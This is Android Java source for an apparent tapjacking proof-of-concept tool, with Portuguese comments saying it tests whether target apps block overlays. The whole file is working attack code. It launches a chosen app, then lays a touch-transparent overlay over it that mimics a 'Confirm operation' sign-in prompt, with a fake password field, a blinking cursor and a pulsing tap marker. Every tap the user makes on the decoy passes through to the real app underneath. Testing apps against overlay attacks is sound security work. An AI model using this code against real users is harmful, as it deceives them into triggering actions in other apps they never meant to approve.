package dev.tapkit;

import android.animation.ObjectAnimator;
import android.animation.ValueAnimator;
import android.app.Activity;
import android.content.SharedPreferences;
import android.graphics.Canvas;
import android.graphics.Color;
import android.graphics.Paint;
import android.graphics.PixelFormat;
import android.graphics.drawable.GradientDrawable;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.view.animation.DecelerateInterpolator;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.TextView;

/**
 * Sobreposicao sobre o alvo (tapjacking), com apresentacao realista.
 *
 * A camada nao e' um retangulo laranja: e' um cartao que imita a tela de
 * confirmacao de um aplicativo (titulo, mensagem e um campo), com animacao de
 * entrada (fade + deslize) e um indicador de toque que pulsa no ponto onde o
 * usuario acha que esta tocando.
 *
 * O ponto tecnico continua o mesmo: a janela e' criada com FLAG_NOT_TOUCHABLE,
 * de modo que o toque atravessa para o aplicativo de baixo. O cartao e' a
 * isca; o alvo e' quem executa a acao.
 *
 * Defesas que o teste mede no alvo:
 *  - HIDE_OVERLAY_WINDOWS / setHideOverlayWindows(true): a camada nem aparece;
 *  - setFilterTouchesWhenObscured(true): o alvo descarta o toque marcado como
 *    obscurado.
 */
public class OverlayActivity extends Activity {

    private static final String TAG = "POC-OVERLAY";
    private static final int LARANJA = 0xFFEA5F2A;
    private static final int CARTAO = 0xFF151A22;

    private WindowManager wm;
    private View camada;
    private TouchRipple ripple;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        SharedPreferences p = getSharedPreferences(ManagerActivity.PREFS, MODE_PRIVATE);
        final String pkg = p.getString(ManagerActivity.K_ALVO_PKG, "");
        final String lbl = p.getString(ManagerActivity.K_ALVO_LABEL, "");

        LinearLayout raiz = new LinearLayout(this);
        raiz.setOrientation(LinearLayout.VERTICAL);
        raiz.setBackgroundColor(Color.parseColor("#0B1220"));
        raiz.setPadding(48, 48, 48, 48);

        TextView t = new TextView(this);
        t.setTextColor(Color.WHITE);
        t.setTextSize(14);
        t.setText("Overlay\n\nTarget: " + lbl + "\n" + pkg
                + "\n\nThe layer mimics a confirmation prompt. It is "
                + "FLAG_NOT_TOUCHABLE: the touch falls through to the app underneath.");
        raiz.addView(t);

        Button b1 = new Button(this);
        b1.setText("Launch target and apply layer");
        b1.setOnClickListener(v -> lancarAlvo(pkg));
        raiz.addView(b1);

        Button b2 = new Button(this);
        b2.setText("Remove layer");
        b2.setOnClickListener(v -> removerCamada());
        raiz.addView(b2);

        setContentView(raiz);
    }

    private void lancarAlvo(String pkg) {
        android.content.Intent i = getPackageManager().getLaunchIntentForPackage(pkg);
        if (i == null) {
            Log.w(TAG, "no launcher activity for " + pkg);
            return;
        }
        Log.i(TAG, "launching target " + pkg);
        startActivity(i);
        new Handler(Looper.getMainLooper()).postDelayed(this::aplicarCamada, 1400);
    }

    private void aplicarCamada() {
        if (camada != null) {
            return;
        }
        wm = (WindowManager) getSystemService(WINDOW_SERVICE);

        int larguraTela = getResources().getDisplayMetrics().widthPixels;
        int alturaTela = getResources().getDisplayMetrics().heightPixels;

        // --- o cartao que imita a confirmacao do app ---
        LinearLayout cartao = new LinearLayout(this);
        cartao.setOrientation(LinearLayout.VERTICAL);
        cartao.setPadding(dp(24), dp(22), dp(24), dp(18));

        GradientDrawable fundo = new GradientDrawable();
        fundo.setColor(CARTAO);
        fundo.setCornerRadius(dp(18));
        fundo.setStroke(dp(1), 0xFF2A323F);
        cartao.setBackground(fundo);
        cartao.setElevation(dp(12));

        TextView titulo = new TextView(this);
        titulo.setText("Confirm operation");
        titulo.setTextColor(Color.WHITE);
        titulo.setTextSize(19);
        cartao.addView(titulo);

        TextView corpo = new TextView(this);
        corpo.setText("To continue, confirm your sign-in details.");
        corpo.setTextColor(0xFFAEB7C6);
        corpo.setTextSize(14);
        corpo.setPadding(0, dp(10), 0, dp(16));
        cartao.addView(corpo);

        final TextView campo = new TextView(this);
        campo.setText("Password");
        campo.setTextColor(0xFF6E7A8C);
        campo.setTextSize(14);
        campo.setPadding(dp(14), dp(14), dp(14), dp(14));
        GradientDrawable caixa = new GradientDrawable();
        caixa.setColor(0xFF0E131B);
        caixa.setCornerRadius(dp(10));
        caixa.setStroke(dp(1), 0xFF39445A);
        campo.setBackground(caixa);
        cartao.addView(campo);

        // cursor piscando: o campo parece receber foco, como num app real
        final String[] cursor = {""};
        new Handler(Looper.getMainLooper()).post(new Runnable() {
            boolean visivel = true;
            @Override public void run() {
                visivel = !visivel;
                campo.setText("Password" + (visivel ? "|" : " "));
                new Handler(Looper.getMainLooper()).postDelayed(this, 520);
            }
        });

        TextView acao = new TextView(this);
        acao.setText("Confirm");
        acao.setTextColor(Color.WHITE);
        acao.setTextSize(15);
        acao.setGravity(Gravity.CENTER);
        acao.setPadding(0, dp(14), 0, dp(14));
        GradientDrawable botao = new GradientDrawable();
        botao.setColor(LARANJA);
        botao.setCornerRadius(dp(10));
        acao.setBackground(botao);
        LinearLayout.LayoutParams lpAcao = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lpAcao.topMargin = dp(16);
        cartao.addView(acao, lpAcao);

        // --- janela da camada ---
        LinearLayout invólucro = new LinearLayout(this);
        invólucro.setOrientation(LinearLayout.VERTICAL);
        invólucro.setGravity(Gravity.CENTER_HORIZONTAL);
        invólucro.setPadding(dp(20), 0, dp(20), 0);
        invólucro.addView(cartao);

        int tipoJanela = Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                : WindowManager.LayoutParams.TYPE_PHONE;

        WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                larguraTela,
                WindowManager.LayoutParams.WRAP_CONTENT,
                tipoJanela,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                        | WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE
                        | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
                PixelFormat.TRANSLUCENT);
        lp.gravity = Gravity.TOP;
        lp.y = (int) (alturaTela * 0.30);

        camada = invólucro;

        // --- animacao de entrada: o cartao sobe e aparece ---
        invólucro.setAlpha(0f);
        invólucro.setTranslationY(dp(40));

        try {
            wm.addView(camada, lp);

            ObjectAnimator fade = ObjectAnimator.ofFloat(invólucro, View.ALPHA, 0f, 1f);
            fade.setDuration(280);
            ObjectAnimator sobe = ObjectAnimator.ofFloat(invólucro, View.TRANSLATION_Y, dp(40), 0f);
            sobe.setDuration(340);
            sobe.setInterpolator(new DecelerateInterpolator(1.6f));
            fade.start();
            sobe.start();

            // marcador de toque pulsando sobre o botao falso
            ripple = new TouchRipple();
            WindowManager.LayoutParams lpr = new WindowManager.LayoutParams(
                    dp(140), dp(140), tipoJanela,
                    WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                            | WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE
                            | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
                    PixelFormat.TRANSLUCENT);
            lpr.gravity = Gravity.TOP | Gravity.CENTER_HORIZONTAL;
            lpr.y = lp.y + dp(250);
            wm.addView(ripple, lpr);
            ripple.iniciar();

            Log.i(TAG, "camada aplicada sobre " + prefsAlvo());
        } catch (Exception e) {
            Log.e(TAG, "addView falhou: " + e);
            camada = null;
        }
    }

    /** Circulo que pulsa, marcando o ponto onde o usuario toca na isca. */
    private class TouchRipple extends View {
        private final Paint p = new Paint(Paint.ANTI_ALIAS_FLAG);
        private float escala = 0.5f;

        TouchRipple() {
            super(OverlayActivity.this);
            p.setStyle(Paint.Style.STROKE);
            p.setStrokeWidth(dp(3));
            p.setColor(0xCCEA5F2A);
        }

        void iniciar() {
            ValueAnimator a = ValueAnimator.ofFloat(0.5f, 1.0f, 0.5f);
            a.setDuration(1200);
            a.setRepeatCount(ValueAnimator.INFINITE);
            a.addUpdateListener(v -> {
                escala = (float) v.getAnimatedValue();
                invalidate();
            });
            a.start();
        }

        @Override
        protected void onDraw(Canvas c) {
            float r = Math.min(getWidth(), getHeight()) / 2f * escala;
            c.drawCircle(getWidth() / 2f, getHeight() / 2f, r, p);
        }
    }

    private String prefsAlvo() {
        return getSharedPreferences(ManagerActivity.PREFS, MODE_PRIVATE)
                .getString(ManagerActivity.K_ALVO_PKG, "");
    }

    private void removerCamada() {
        if (camada != null && wm != null) {
            try {
                wm.removeView(camada);
                if (ripple != null) {
                    wm.removeView(ripple);
                    ripple = null;
                }
                Log.i(TAG, "camada removida");
            } catch (Exception ignored) {
            }
            camada = null;
        }
    }

    @Override
    protected void onDestroy() {
        removerCamada();
        super.onDestroy();
    }

    private int dp(int v) {
        return Math.round(v * getResources().getDisplayMetrics().density);
    }
}
